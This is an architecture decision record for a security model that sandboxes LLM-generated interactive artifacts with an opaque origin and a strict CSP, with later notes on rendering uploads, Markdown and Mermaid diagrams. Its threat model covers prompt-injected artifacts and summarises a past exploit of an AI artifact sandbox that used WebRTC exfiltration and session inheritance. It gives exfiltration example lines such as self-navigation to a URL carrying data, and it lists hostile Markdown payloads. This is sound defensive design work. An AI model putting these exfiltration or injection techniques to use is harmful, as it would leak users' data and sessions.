# ADR-0089 — Artifact Execution Security Model (Sandbox the Execution, Don't Sanitize the Output)

**Status:** Implemented — 2026-06-07 (FRE-509 Worker CSP · FRE-510 iframe sandbox flip · FRE-511 sanitizer retirement · FRE-512 envelope-integrity verification; prod-verified `make verify-envelope` exit 0, 12/12 directives exact). **Addendum A (FRE-525, 2026-06-08):** realizes the D2a curated toolkit + the "toolkit contents and versioning policy" open decision — see [Addendum A](#addendum-a--curated-toolkit-realization-fre-525) below. **Addendum B (FRE-1872, 2026-12-16):** `application/zip` becomes an allowed artifact type, download-only — see [Addendum B](#addendum-b--the-zip-artifact-a-download-only-type-fre-1872) below.
**Deciders:** Project owner
**Related:** ADR-0070 (Output Channel Model — its **D7 "documents not apps" sandbox posture is superseded here**), ADR-0069 (R2-Backed Artifact Substrate — the Worker origin + serving path this rides on), ADR-0088 (Execution Topology Observability Contract — the **observable-first done-bar this inherits**), ADR-0064 (Inbound User Identity via Cloudflare Access — the auth layer in front of the artifact origin), ADR-0063 (Primitive Tools / Action-Boundary Governance — conservative-by-default posture). **Supersedes:** the FRE-496 *strip-and-deliver* sanitizer (as a security mechanism) and the FRE-500 *flag-the-strip-off* bridge. **Ratifies + reframes:** FRE-397 (the artifact-tier thread). **Depends on (L0):** FRE-506 (gate-decision / envelope-integrity telemetry). **Adjacent (separate ADR):** FRE-497 (self-correcting deterministic gates).
**Implements:** FRE-504 (thread 5) → the new **Artifact Execution Security** pillar (L2). Spawned by FRE-508.
**Spec:** `docs/specs/SESHAT_PROGRAM_ARCHITECTURE.md` (§4 L2 — Artifact Execution Security)
**Evidence:** trace `87cbd720` / artifact `da216aa4` (decomposition first-run shipped ~33 KB of live JS to a live URL with no sanitization banner, no reject event, and **no telemetry**); `docs/research/2026-06-06-decomposition-first-run-findings.md`; code audit (cited inline)

---

## Context

### The measured problem

The 2026-06-06 decomposition first-run (trace `87cbd720`) committed artifact `da216aa4` containing **~33 KB of live JavaScript** (`<script>` + inline `onclick`) to a live URL — with **no sanitization banner, no reject event, and no telemetry** — while FRE-496 / ADR-0070 D7 supposedly *hard-fails* interactive `<script>` on the single-agent path (`tools/artifact_tools.py:1175`, `_validate_html_output`). The gate was simultaneously **inconsistent** (it fired on one path, silently let the decomposition path through) and **invisible** (it took manual forensics to discover it hadn't fired). The JS happened to be benign; nothing in the system knew that, or would have known otherwise.

### The deeper problem: the posture itself is wrong

The current posture is **sanitize-output**. The model generates JavaScript to satisfy an "interactive" request; the server tries to detect and strip it (`_SCRIPT_TAG_RE`, `_sanitize_sandbox_violations`, `artifact_tools.py:726–759`) and deliver a degraded static artifact (FRE-496 strip-and-deliver). This is wrong on three independent axes:

1. **Adversarial.** A regex sanitizer must be *complete and correct at removal* — miss one vector and it ships the danger. The code already carries the scar tissue: bad-tag-filter handling for `</script bar>` (CWE-116, CodeQL `py/bad-tag-filter`), glued `"onclick=` handlers, unterminated truncated tags. This is a treadmill, and the owner's standing position is that sanitizers are the wrong tool unless they are sophisticated programs in their own right.
2. **Lossy.** When it *works*, it degrades the artifact — the model produced an interactive teaching tool, the user receives a stripped static husk.
3. **Bypassable.** It did not even fire on the decomposition path (`da216aa4`).

The reaction to this pain was FRE-500: flag the strip **off** by default, shipping unsandboxed JS intact. That is the *opposite* failure — it trades a lossy-but-contained posture for a loud-but-uncontained one. Both are symptoms of the same root: **trying to make safety a property of the bytes instead of the container.**

### The goal

The owner needs the agent to be **free to create dynamic, interactive, visually engaging artifacts for teaching, demonstration, and learning** — and to stay secure while doing so. The reconciliation that makes both possible: **interactivity does not require the network.** Sliders, simulations, explorable diagrams, 3-D visualizers, animations, charts — all run fully client-side, self-contained, with zero outbound traffic. The security tax is paid only at the *network and session boundary*, which teaching artifacts almost never need to cross. The slogan: **free to compute, locked down to communicate.**

### What already exists (the fix is mostly a posture flip, not infrastructure)

- `artifacts.example.com` is **already a separate origin** — a Cloudflare Worker over R2, behind Cloudflare Access (ADR-0069 D2).
- `ArtifactViewer.tsx` **already loads artifacts cross-origin** in `<iframe sandbox="">` (`seshat-pwa/src/components/ArtifactViewer.tsx:182`).

The expensive part of safe interactive artifacts — an isolated origin — is built. What remains is a posture decision and a one-attribute flip, not an infrastructure project (FRE-397 reached the same conclusion).

### Threat model

| Dimension | Today | Designed-for |
|---|---|---|
| Users | Single owner | **Multi-user, dedicated trusted group** |
| Artifacts | Private (author == viewer) | **Shared within the group** (future) |
| Conversations | Private | **Stay private** |
| Edge | Cloudflare Access | unchanged |

The artifact's code is **untrusted by provenance**: it is LLM-authored and reachable by prompt injection through retrieved KG content, web-search results, or pasted text — *regardless of who requested the artifact*. The adversary is a hostile or injected artifact; the assets are (a) the viewer's authenticated session, (b) other users' private conversations behind the same Access edge, and (c) other artifacts. The shared-artifact future converts a private nuisance into **stored XSS across users** — User A's injected artifact, opened by User B, attacking B's session. Origin isolation is therefore not a nicety; **it is the control that keeps "conversations private, artifacts shared" true.**

### How the frontier labs do it (convergent prior art)

All three converge on the same shape — opaque/distinct origin + strict CSP + no arbitrary egress:

- **Claude Artifacts** — every artifact runs under a **distinct origin** from the main session with full-site process isolation; strict CSP restricts network; the opaque-origin sandbox **denies `localStorage`/`sessionStorage` outright** ("reads/writes fail silently or throw"); the only sanctioned outbound is a curated callback (`window.claude.complete()`), not open `fetch`.
- **OpenAI Apps/Canvas** — sandboxed iframe + strict CSP; `fetch` allowed only within CSP; **external domains require an explicit human-gated allowlist**; privileged APIs (`alert`/`prompt`/`confirm`/`clipboard`) blocked; subframes off by default.
- **Gemini Canvas** — sandboxed iframe + strict CSP; blocks top-level navigation, popups, and external network requests.

And the instructive failure: a 2025 exploit of Claude's artifact system showed **WebRTC signaling operating outside CSP scope** (exfil to TURN servers) and artifacts **inheriting the viewer's authenticated session** to call the vendor API as the user. Its own conclusion — *"sandboxes securing outbound channels while neglecting alternative protocols create false security boundaries"* — drives two requirements below: the egress denial must be **complete** (not just HTTP), and the artifact must **never** run with an authenticated same-origin context.

*Sources are listed under References.*

---

## Decision

### D1 — Sandbox the execution; retire the sanitizer from the security path

Security is a property of the **container** (an isolated origin with sealed egress), **not** of inspecting or filtering the bytes. The system **does not parse, strip, or reject artifact content to make a security decision.** The walls do not care what executes inside them, so we do not need to know what is inside to be safe.

The existing detection/sanitization code (`_validate_html_output`, `_sanitize_sandbox_violations`, `_SCRIPT_TAG_RE`, et al.) is **removed from the security path**. At most it survives as a cheap, best-effort *label* for analytics ("this artifact declares scripts") that **nothing depends on for safety**. Malformation checks unrelated to security (e.g. min-length, missing `</html>`) may remain as quality/usability validators, not security gates.

### D2 — One universal sealed box for every artifact

There are **no security tiers.** Every artifact — static page or heavy JavaScript — is served into the **same container**:

- **Execution isolation:** the artifact document is forced into a **unique opaque origin** by the **`sandbox` CSP directive** (`sandbox allow-scripts`, below) — a *header-only* directive that sandboxes the top-level document itself, so the opaque origin holds on **both** the embedded *and* the standalone path (D3). On the embedded path the iframe also carries `sandbox="allow-scripts"` as belt-and-suspenders (today's `sandbox=""`). The invariant to rely on: **`sandbox allow-scripts` without `allow-same-origin` gives the document no stable origin identity, so the browser denies `localStorage`, `sessionStorage`, IndexedDB, cookies, and same-origin reads, and the document cannot reach the PWA session or Access cookies.** `allow-scripts` alone does **not** lift the opaque-origin restriction; only `allow-same-origin` would, and it is never granted.
- **Network / resource lockdown (CSP):** one Content-Security-Policy, identical for every artifact, served as a Worker **response header**:

  ```
  default-src 'none';
  script-src  https://artifacts.example.com 'unsafe-inline';
  style-src   https://artifacts.example.com 'unsafe-inline';
  img-src     https://artifacts.example.com data:;
  font-src    https://artifacts.example.com data:;
  connect-src 'none';
  worker-src  'none';
  form-action 'none';
  base-uri    'none';
  frame-ancestors https://agent.example.com;
  webrtc 'block';
  sandbox allow-scripts;
  ```

  Notes on completeness (the egress must be *complete*, not just HTTP — the documented WebRTC bypass is exactly this lesson):
  - **Host-source, not `'self'`.** Because `sandbox` makes the origin opaque, the `'self'` keyword would not match the document's own (opaque) origin; an explicit host-source (`https://artifacts.example.com`) matches by URL and works regardless. (`'self'` would silently break toolkit loading.)
  - **`default-src 'none'`** is the fallback that denies the resource classes not named above — `manifest-src`, `media-src`, `prefetch`/`preconnect`/`dns-prefetch` resource hints, `object-src`, `child-src`, etc. — so they need no separate lines.
  - **`connect-src 'none'`** denies `fetch`/XHR, `WebSocket`, `EventSource`, `navigator.sendBeacon`, and `<a ping>` (CSP3). Resource hints (`prefetch`/`preconnect`/`dns-prefetch`) to **non-allowlisted** origins are denied via the `default-src 'none'` fallback (hints to the allowlisted host are not — see residual note).
  - **`webrtc 'block'`** is the correct CSP3 directive, but **browser support is uneven** — Chromium honors it; WebKit/Firefox may not, and an **unsupported CSP directive is silently ignored**, leaving `RTCPeerConnection`/STUN/TURN available. It is included as the right control where supported and treated as a **bounded residual** elsewhere (see "Two tiers of guarantee" and Consequences). It must not be claimed as a cross-browser closure.
  - **`form-action 'none'`** closes form-POST exfil. The omitted `allow-top-navigation*` sandbox flags stop an artifact from navigating the *parent* PWA, **but do not stop a script from navigating its *own* tab/frame** to an external URL (`location = 'https://x/?data'`, `<meta http-equiv=refresh>`); HTML permits a navigable to navigate itself, and no widely-supported CSP control (`navigate-to` is not dependable) blocks it. **Self-navigation is therefore a bounded residual exfil channel**, not closed here.
  - **`frame-ancestors`** names the **PWA origin** (`agent.example.com`) — **not `'self'`**, which would block the cross-origin PWA embed; it controls *who may frame the artifact* (anti-clickjacking) and is the right tool here (`frame-src` is a control for the *embedder* side, on the PWA).
  - **`worker-src 'none'`** blocks Service/Shared Workers (which would otherwise inherit `script-src` and create a persistent interception/egress surface).

**Two tiers of guarantee (state honestly):**

1. **Hard, cross-browser — the load-bearing guarantee:** an artifact has **no access to anything it was not handed** — no PWA session, no Access cookies, no `localStorage`/storage, no cross-user data, no same-origin reads. This rests on the opaque origin from `sandbox` (well-supported) and holds regardless of what runs inside.
2. **Strong but not uniformly complete — egress denial:** `fetch`/XHR/WebSocket/beacon/forms are blocked cross-browser (`connect-src`/`form-action`). **WebRTC (on browsers lacking `webrtc` support) and self-navigation remain residual channels.** Crucially, tier 1 bounds what they can leak: an artifact can only exfiltrate **what was baked into it**, never the session or another user's data. The standing operating rule that makes this acceptable is therefore **"never bake secrets into an artifact"** (see D4) — and because tier 1 means an artifact cannot *acquire* anything sensitive at runtime, this reduces to a generation-side discipline.

  `script-src https://artifacts.example.com` admits the curated self-hosted toolkit (see D2a); `'unsafe-inline'` admits the agent's own inline JS. **`'unsafe-inline'` is acceptable *here specifically*:** it is dangerous only in a network-enabled, same-origin context where it lets an injected inline script act with real privileges. In an opaque origin (tier 1) there is no session or storage to steal, and `connect-src 'none'` removes the programmatic egress an injected inline script would abuse — the whole artifact is one (untrusted) trust level, so there is no higher-trust script to protect from the inline one. `'unsafe-eval'` is **omitted** (modern toolkit libraries do not need `eval`; free hardening).

  **Sandbox capabilities deliberately *omitted*** (each omission is load-bearing): `allow-same-origin` (the opaque-origin guarantee), `allow-popups` / `allow-popups-to-escape-sandbox` (no `window.open`), `allow-top-navigation` / `allow-top-navigation-by-user-activation` (no navigating the tab to an attacker URL — the standalone navigation-exfil channel), `allow-forms`, `allow-downloads`, `allow-modals`. Only `allow-scripts` is granted.

The agent is therefore **free to build anything inside the box** — full JS, Canvas/WebGL/SVG, animation, computation — because the walls are identical regardless of what runs.

#### D2a — Curated, self-hosted toolkit (no arbitrary CDN)

Version-pinned libraries (e.g. mermaid, a charting lib, three.js) are hosted on the artifact origin (`artifacts.example.com/lib/<name>@<version>.js`). `script-src https://artifacts.example.com` keeps scripts to **our origin only** — never arbitrary internet code. **The "vetted libraries only" property is not provided by the CSP keyword alone** — a host-source admits *any* executable script the Worker serves under that host. It holds only if the Worker also: serves artifact bytes as `text/html` (never as an executable script type), serves executable JavaScript **only** from the `/lib/` path, and sets `X-Content-Type-Options: nosniff` so an artifact cannot be MIME-confused into being loaded as a script. With those Worker-side controls, the toolkit allowlist is *stronger* than CDN-allow (artifacts can run only our vetted code) and matches the frontier-lab model; **without them, it is only "scripts from our host."** These controls are part of this ADR's done-bar (D5/D7).

**Classic scripts, not ES modules.** Because the `sandbox` directive makes the document origin serialize as `null`, ES-module and some font/`fetch`-style subresource loads are subject to CORS and would require the Worker to emit `Access-Control-Allow-Origin` for a null origin. To avoid that fragility, the toolkit is delivered as **classic `<script src>`** (host-source matching, no CORS preflight); module delivery, if ever needed, must carry the appropriate CORS headers and is a curation-ticket decision.

#### Note (2026-12-02, FRE-1794) — photo and PDF uploads are served as their own type

This ADR was written for agent-made pages. It had no rule for uploads, so `/{id}` sent a photo or a PDF as `text/html`, and the browser showed its bytes as text. From this note, `/{id}` serves exactly five types as themselves: `image/png`, `image/jpeg`, `image/gif`, `image/webp` and `application/pdf`. The Worker sends its own fixed `Content-Type` value, never the stored text, with `nosniff` and this CSP:

```
default-src 'none';
frame-ancestors https://agent.example.com;
form-action 'none';
base-uri 'none';
```

Every other value keeps `text/html` and the D2 CSP. This includes SVG, every script or stylesheet type, and a malformed, unknown or missing type.

**Why the D2a script boundary still holds:** none of the five types is a script type or a stylesheet type, and `nosniff` makes the browser refuse each one as a `<script>` or a stylesheet. `nosniff` also stops a browser from treating HTML bytes under one of these types as a page. Executable JavaScript still comes only from `/lib/`.

**Why there is no `sandbox` directive:** the browser shows a photo without page script, and Chromium does not show a PDF in a sandboxed document. This is the media CSP of the share hostname (ADR-0153 Amendment 1, L7), with the PWA as the only allowed embedder. A PDF can hold links and its own script, so here the isolation of the browser's PDF viewer is the boundary, not this CSP.

**PWA:** the viewer shows the four photo types in an `<img>`, not in the iframe, because a browser does not scale an image document inside an iframe. An `<img>` decodes pixels and runs no script, so it needs no sandbox. The PWA origin cannot read the pixels, because the Worker sends no CORS header. Every other type, SVG and HTML included, stays in the iframe with `sandbox="allow-scripts"`. A PDF does not show there, so a PDF has only **Open**. Never remove the iframe sandbox to show one.

#### Note (2026-12-06, FRE-1829) — Markdown artifacts are shown as formatted pages

An agent can store `text/markdown` (`artifact_write`, `notes_write`, and uploads). `/{id}` sent those bytes as `text/html`, so the browser showed unformatted text. The owner's decision: the stored object stays Markdown, byte for byte, and the Worker does the rendering at view time. No HTML copy is stored.

**What the Worker sends.** For a stored type that parses to exactly `text/markdown` (same strict parse as FRE-1794), `/{id}` answers with a small HTML page and **the D2 CSP, unchanged**, with `nosniff`. The page holds the Markdown source, escaped (`&`, `<`, `>`) in a `<pre>`, so no tag of the source can start. It loads one parser, `markdown-it@15.0.3`, from `/lib/markdown-it@15.0.3/markdown-it.umd.min.js` (D2a: a pinned file of our own host, as a classic script). A short inline script then renders the source into the page. If the parser does not load, the reader sees the escaped source. *Update 2026-12-22 (FRE-1939): the parser moved to `markdown-it@15.1.1` (GHSA-jhpg-x5vq-g93g, fixed in 15.1.0). The path and the SHA-384 above are the first pin. The current pin is in `scripts/verify_share_envelope.py`.*

**Why the parser runs in the sandbox and not in the Worker.** The Worker is the trusted part of this model, and it has a small CPU budget. A measured render of a dense 24 KB document took 30 to 60 ms in Node, and the Workers plan of the account is not verified (the free plan allows 10 ms of CPU per request). The parser has had several quadratic-time and ReDoS advisories. In the sandbox, such a fault stops only the reader's own tab. The Worker stays a thin envelope.

**Raw HTML and links.**
- The parser runs with `html: false`. Raw HTML in the Markdown, such as `<script>`, `<img onerror>`, `<iframe>` or `<svg onload>`, shows as text and never becomes markup.
- A link keeps only `http`, `https`, `mailto` and targets with no scheme. A `javascript:`, `vbscript:`, `data:`, `blob:`, `ftp:` or custom-scheme target shows as text. Each link has `rel="noopener noreferrer nofollow"` and `referrerpolicy="no-referrer"`, and no `target`.
- A remote image is a text link, because `img-src` blocks remote images.
- This is defence in depth. If the page ran an injected script, it would still be in the D2 sealed box with an opaque origin and `connect-src 'none'`.

**Raw source.** `?raw` on a Markdown artifact returns the stored bytes, unchanged, as `text/plain; charset=utf-8`, with `nosniff` and the D2 CSP. `Content-Length` is the size of the R2 object. `?raw` has no effect on any other type. A browser does not run `text/plain` with `nosniff` as a script or a page.

**What does not change.** Every other value keeps its exact headers: the five media types (FRE-1794), `text/html`, SVG, and every unknown or malformed value. The probe branch does not change. The `/lib/` headers do not change. The agent reads the Markdown from R2 through the store and never through the Worker, so it sees the source.

**Limits, stated honestly.**
- There is no `integrity` attribute on the parser tag on the artifact host. A script with `integrity` needs a CORS answer, and `/lib/` on the artifact host sends no CORS header (D2a). The pin is the versioned path and the bytes in R2. The Worker repository holds the vendored file and a test that pins its SHA-384.
- A link works with **Open**. In the **Expand** viewer, the sandbox has no `allow-popups` and no `allow-top-navigation`, so a link click loads in the frame. Most sites refuse to be framed. This is the D2 omission, and it stays.
- A Markdown note (`type = note`) is served in the same way, because the Worker keys on the stored content type and not on the row type.
- The share host served no Markdown when this note was written. Since FRE-1830 (2026-12-06) it does: the page above, with the share sandbox CSP and the parser from `/lib/` of the share host, no `?raw`, no source link (ADR-0153 A1.11). `make verify-share-boundary` checks that the share host serves the pinned parser bytes from `/lib/`.
- A Markdown file above 1 MiB of stored bytes gets the `?raw` answer (plain text) in place of the page, so the Worker never holds a large file in memory to build a page.

#### Note (2026-12-23, FRE-1950) — Markdown pages draw their mermaid blocks

A Markdown page showed a `mermaid` block as a code block. The chat (FRE-315) and the HTML pages (FRE-396, drawn by the gateway with `mmdc` before the upload) already drew diagrams. The owner's decision for Markdown: the stored file stays Markdown, byte for byte, and the page draws the diagram when it is viewed (way A of the ticket). The CSP does not change.

**What the page does.** After the parser has made the HTML, the page script looks for `pre > code.language-mermaid`. With no such block it stops there, and the page loads no further file. With at least one block, it adds one classic `<script>` for `/lib/mermaid@11.16.1/mermaid.min.js` (D2a: a pinned file of our own host, so on the share host the path is under `https://<share>/lib/`). It then draws the blocks one after the other.

**Settings, and what a diagram cannot change.**
- `securityLevel: "strict"` and `htmlLabels: false`, so a label is SVG text and never an HTML label. A drawn page has no `foreignObject`.
- `secure` lists `securityLevel`, `htmlLabels`, `flowchart`, `theme`, `themeCSS`, `themeVariables`, `maxTextSize`, `maxEdges`, `startOnLoad`, `suppressErrorRendering` and `secure`. A `%%{init}%%` directive in the diagram cannot change any of them.
- Before the SVG goes into the page, the script refuses any SVG that holds `script`, `foreignObject`, `iframe`, `object`, `embed` or a SMIL element, and removes each `on*` attribute and each `href` that is not `http`, `https`, `mailto` or `#`. This is a second layer on top of the sanitizer of Mermaid. The last layer is the sandbox of D2.
- A page draws its first 12 diagrams. A diagram of more than 50000 characters is not sent to Mermaid.
- A diagram that fails, or a file that does not load, keeps its source text on the page with one short note. The rest of the page is drawn as before.
- The colours are those of `MermaidBlock` in the PWA (a dark figure on both themes), and the version is the same as in the PWA, so a diagram looks the same in both places. The figure has a "view source" button. It has no download and no copy button, because the sandbox omits `allow-downloads` and has no clipboard.

**Check that the CSP stays as it is (spike, 2026-12-23).** The real page ran in Chromium, WebKit and Firefox (the builds of Playwright 1.60.0: chromium-1223, webkit-2287, firefox-1522), top-level (opaque origin) and in an iframe with `sandbox="allow-scripts"`, with the exact CSP of D2 (and the share CSP on the share path). A flowchart, a sequence diagram and a mindmap were drawn with no CSP violation. Fifteen diagram types were drawn, and none of them made a `foreignObject`. A seeded check turns HTML labels on and shows that the check finds a `foreignObject` in Chromium and WebKit, so the count of 0 is real. The types: flowchart, sequence, mindmap, class, state, ER, Gantt, pie, git graph, timeline, C4, quadrant, XY chart, Sankey and block. Mermaid needs no `unsafe-eval`, no `connect-src` and no `img-src` beyond the existing rule.

**Size and time.** `dist/mermaid.min.js` is 3,566,058 bytes: 971,546 gzip (level 9), 739,349 brotli. Only a page with a diagram loads it. On the artifact host `/lib/` is cached as `immutable`. The share host sends `no-store` (ADR-0153 L7), so a share page with a diagram loads it again at each view. CPU time from the start of the page to three drawn diagrams, local files (no network): about 0.65 s at normal speed, 1.7 s with a 4x CPU slow-down, 2.5 s with 6x (Chromium). The drawing alone took 0.26 to 0.29 s in Chromium, 0.32 to 0.34 s in WebKit and 0.21 to 0.23 s in Firefox on the server CPU. A phone adds the download of about 0.74 MB.

**Audit of the bundle (GHSA-mc5p-3gj7-h877 and others).** The prebuilt file carries its own copies of its dependencies. By the lock file of the upstream tag `mermaid@11.16.1` they are `es-toolkit` 1.45.1 and `dompurify` 3.4.0. An override in a `package.json` does not change that file, and no release of mermaid (11.17.2, 13.0.0) bundles a fixed `es-toolkit`: 11.17.2 has 1.45.1, and 13.0.0 has 1.53.0 (the fix is 1.53.1).
- GHSA-mc5p-3gj7-h877 is in `template` of `es-toolkit/compat`, which builds a function with `new Function`. Mermaid imports only `clone`, `memoize` and `merge` from `es-toolkit/compat`. The file has no `template` (no `__p +=`, no `sourceURL`). Also, the CSP has no `unsafe-eval`: the browser test of the Worker repository runs `new Function` in the sandboxed page, and the browser throws `EvalError` and reports a `script-src` violation. So the fault cannot run here.
- The bundled `dompurify` 3.4.0 has advisories (IN_PLACE, `SAFE_FOR_TEMPLATES`, custom elements). The file uses `DOMPurify.sanitize` with the default modes, and neither of these two options. This is why the page keeps its own second layer and the sandbox. The PWA does not use the prebuilt file. It builds Mermaid from its own lock file, with `dompurify` 3.5.1 and `es-toolkit` 1.53.1 (FRE-1950 base, after the lock-file fix on main), so only the page file has the older copies. Moving them needs a new Mermaid release, and 11.17.2 (the last 11.x) still has `dompurify` 3.4.12.

**Where it is checked.** The Worker repository holds the vendored file and the Worker test that pins its SHA-384, with the pin of the page script. `scripts/verify_share_envelope.py` pins the same SHA-384, and `make verify-share-boundary` checks that the share host serves the file. A browser test in the Worker repository (not run by CI) runs the real page in Chromium and WebKit with hostile diagrams: a script in a label, an event handler in a label, a `click` handler, a `javascript:` link, an `init` directive for `securityLevel`, `htmlLabels` and `themeCSS`, HTML in a mindmap node and a message, and a very large diagram. The inventory entry `mermaid-artifact-worker` puts the file in the library watch.

**Where it shows.** The viewer (embedded and with **Open**), the share link, and the live card of a Markdown artifact in a chat message (FRE-1949, the same sandboxed frame). A chat card with a diagram loads the file once, and the artifact host caches it as `immutable`.

**What does not change.** The CSP (D2), the sandbox, `/lib/` headers, `?raw`, the 1 MiB limit and the rule that raw HTML in the Markdown shows as text. The HTML pages keep the render of the gateway (`mmdc`), and the chat keeps `MermaidBlock`.

### D3 — The CSP header is the single primary boundary on both delivery paths (tier-1 complete, tier-2 bounded)

There are two delivery paths, and the security model must hold identically on both:

- **Embedded** (in-PWA drawer): the artifact loads in an iframe.
- **Standalone** (`artifacts.example.com/{id}` opened in a tab): the artifact is a **top-level document — no iframe, therefore no `sandbox` *attribute*.**

The key realization (and the reason the standalone path is **not** weaker): the **`sandbox` CSP *directive*** is a header-only directive that sandboxes the document **itself** — top-level or framed alike. So the **CSP, served as a Worker response header on the artifact bytes** (never a `<meta>` tag — a header cannot be content-stripped, covers both paths, and `<meta>` cannot carry `sandbox`/`frame-ancestors` anyway), carries **both** the egress lockdown **and** the opaque-origin sandboxing. It is therefore the **single primary boundary present on both paths** — tier-1 complete (opaque origin) and tier-2 bounded (egress; D2). The iframe `sandbox` *attribute* on the embedded path is pure **defense-in-depth**, not load-bearing.

Design rule: **the standalone path gets the same opaque origin and egress lockdown as the embedded path, from one header.** This makes the load-bearing guarantee (no access to session/storage/cross-user data — tier 1 in D2) hold identically on both paths; it does **not** by itself close self-navigation exfil (tier 2 residual, D2/D4). Cloudflare Access in front of the origin governs *who can reach* the artifact; it does **not** constrain artifact code once loaded — the browser sandbox + CSP is the artifact-code boundary, not Access.

### D4 — Network is default-deny; egress and a model-bridge are future, flagged capabilities

`connect-src 'none'` (plus `form-action 'none'` and no popups/top-navigation; `webrtc 'block'` where supported — D2). With programmatic egress denied cross-browser, artifacts are **sealed for the channels that matter today** (the residuals — self-navigation, WebRTC-on-unsupported-browsers — are bounded by tier 1; see Honest limit). The agent is **not** given any open path to the outside world.

Two distinct sanctioned channels are named for the future — both **out of scope here**, each a flagged capability requiring its own implementation. They are ordered by preference: the model-bridge is the *narrower and safer* of the two and should be reached for first when a real need appears.

**(a) Primary-model → artifact bridge (preferred; no internet at all).** The richest "live data" source is usually **our own primary model**, not the open web — the owner's point, and the proven pattern (claude.ai's `window.claude.complete()`). Realized as a **parent-brokered `postMessage` bridge**: the embedded artifact posts a request to the PWA parent, the PWA calls the model/gateway under normal governance + identity + cost accounting, and posts the result back. This needs **no network egress from the artifact at all** (`postMessage` is a parent↔frame channel, not governed by `connect-src`; it works from an opaque-origin sandboxed iframe), so `connect-src` stays `'none'`. It is **embedded-path only** (a standalone tab has no trusted parent to broker). This keeps the artifact sealed while letting the agent feed it information on demand.

**(b) Allowlisting Worker proxy (only if a genuine external upstream is required).** When data must come from *outside* our system:
- flip `connect-src 'none'` → `connect-src https://artifacts.example.com` (host-source, not `'self'` — `'self'` is opaque under the `sandbox` directive; the artifact may address **its own origin and nowhere else**), **and**
- add a **server-side allowlisting proxy on the artifact Worker**: the artifact calls `…/proxy?url=<upstream>`; the Worker (trusted, server-side, with **no user credentials in the artifact context**) validates against an **allowlist** (never a blocklist), applies threat checks / response scanning / limits, then forwards.

The browser wall is what makes the proxy **unavoidable**: with `connect-src` restricted to our host, even a hostile artifact *cannot* `fetch` direct, so all *programmatic* egress is forced through our origin — enforcement does not depend on the agent cooperating. Ergonomics (a `seshatFetch()` toolkit helper that routes through the proxy, or a `seshatAsk()` helper over the model-bridge) are a separate layer from enforcement (the wall / the parent broker). **Open `fetch` to arbitrary origins is never permitted in either channel.**

**Honest limit — egress is bounded, never perfect, and partly *already present*:** *any* egress channel can smuggle data inside a permitted request (`GET allowed.site/<base64-secret>`); allowlisting bounds but does not eliminate this. And note the residual channels that exist **today** even with `connect-src 'none'` — self-navigation and (on unsupported browsers) WebRTC (D2 tier 2). All of these are bounded the same way: the opaque origin (D2 tier 1) means an artifact only ever holds **what the agent handed it**, so the leakable surface is the artifact's own baked-in content, never the session or another user's data. The standing rule across present residuals and any future egress is therefore the same: **never bake secrets into an artifact** (and, for the future proxy: allowlist-only, default-off, per-artifact opt-in).

### D5 — Telemetry watches envelope integrity, not content (the L0 dependency)

Because security no longer depends on a content verdict, the FRE-506 "gate decision" is reframed from content-judgment vocabulary (`pass`/`reject`/`strip`/`bypass`) to **envelope integrity**:

> Did every served artifact actually receive its walls? — CSP header present and correct, embedded with the correct `sandbox` attributes.

The alarm-worthy event is no longer "dangerous content slipped a filter" but **"an artifact was served without its CSP header"** (or with a CSP missing a required directive) — a deterministic *delivery* failure, not a guess. This ADR **depends on FRE-506** to provide that signal and **inherits ADR-0088's observable-first done-bar**: this security capability is **not shippable-to-default until its envelope decisions are observable.** "It renders" is not the bar; "every served artifact is provably wrapped, and a bare delivery is loud" is.

**Scope boundary (so D1 and D5 do not drift):** envelope telemetry records the *posture applied* (CSP header present + exact directive set, sandbox attributes, served MIME) — it **never inspects, classifies, or persists artifact bytes or generation prompts as a security verdict.** The optional analytics *label* of D1 (e.g. "declares scripts") is likewise non-load-bearing and explicitly not a gate. Security depends on the walls; telemetry observes whether the walls were applied — neither judges content.

### D6 — Designed for shared-multi-user; opaque origin on both paths is day-one, not gated

Because the `sandbox` CSP directive (D2/D3) yields an opaque origin on **both** the embedded and standalone paths from day one, the cross-user invariants that the shared-artifact future needs are satisfied **now**, at no extra cost for the single-user present:

- **No same-origin authority** to the PWA session or Access cookies — so a shared, possibly-injected artifact opened by another user cannot act as that user or read their private conversations. (Cloudflare Access being `HttpOnly` is **not** the argument — `HttpOnly` cookies are still *sent* by the browser on navigations/subresource requests; the actual guarantee is the opaque-origin sandbox + `connect-src 'none'` + the omitted navigation flags, which mean such requests cannot be *made* and carry no exfil.)
- **No shared storage between artifacts** — the opaque origin denies `localStorage`/IndexedDB/cookies on *both* paths, so the cross-artifact storage channel that a shared real origin would create simply does not exist. There is therefore **no standalone-hardening gate to clear before sharing.**

What remains genuinely out of scope: artifact **sharing mechanics** (permissions, visibility, the group model) — a separate ADR. This ADR fixes only the **security invariants** that make sharing safe to build. **Per-artifact subdomains** (`{id}.artifacts.example.com`) are named as a *future* option **only if** persistent, per-artifact server-side storage is ever introduced (stateful artifacts) — at which point opaque origins no longer suffice to isolate artifacts from each other. Until that exists, they are unnecessary.

### D7 — Supersession and scope boundaries

- **Supersedes ADR-0070 D7** ("documents not apps; `sandbox=""` by default; interactivity needs an ADR amendment"). This *is* that amendment, generalized: the default is now a sealed, script-capable box. ADR-0070 D1–D6 (the channel model, the artifact-card UX) are unchanged.
- **Supersedes the FRE-500 bridge.** FRE-500 flagged the strip *off* as a temporary measure; this model removes the strip-as-security entirely and replaces it with the sandbox, so the bridge's re-enable condition (FRE-397 Tier-2) is satisfied by this ADR.
- **FRE-397 is ratified and reframed.** Its owner-approved direction (interactive JS via the already-isolated origin; curated self-hosted toolkit, here refined to a host-source `script-src` per D2a) is adopted. Its **"tiers" are reframed**: static-vs-script is *not* a security distinction (one box covers both). What remains of "tiers" is an optional **portability** axis — server-rendering a diagram to inline SVG makes an artifact *self-contained and portable* ("travels with the file") versus a hosted JS artifact ("view-on-origin only") — a **product/generator** choice, not a second sandbox.
- **FRE-497 (self-correcting gates) is adjacent, not absorbed.** Under sandboxing, `<script>` is no longer a rejection, so the *artifact-script* gate that seeded FRE-497 dissolves. FRE-497's pattern remains relevant for *other* deterministic, model-correctable gates (malformed HTML, plan-cap) and is decided in its own ADR.

---

## Consequences

### Positive

- **The agent gets near-total creative freedom** inside a box that is safe **once the walls are correctly deployed and verified** (D5/D7) — the teaching/learning goal is met without an adversarial fight over content.
- **No sanitizer treadmill.** The fragile, CWE-116-prone regex strip leaves the security path; safety stops depending on enumerating every dangerous construct.
- **One model, no tiers.** Static and interactive artifacts share one container and one rule set — simpler to reason about, implement, and audit.
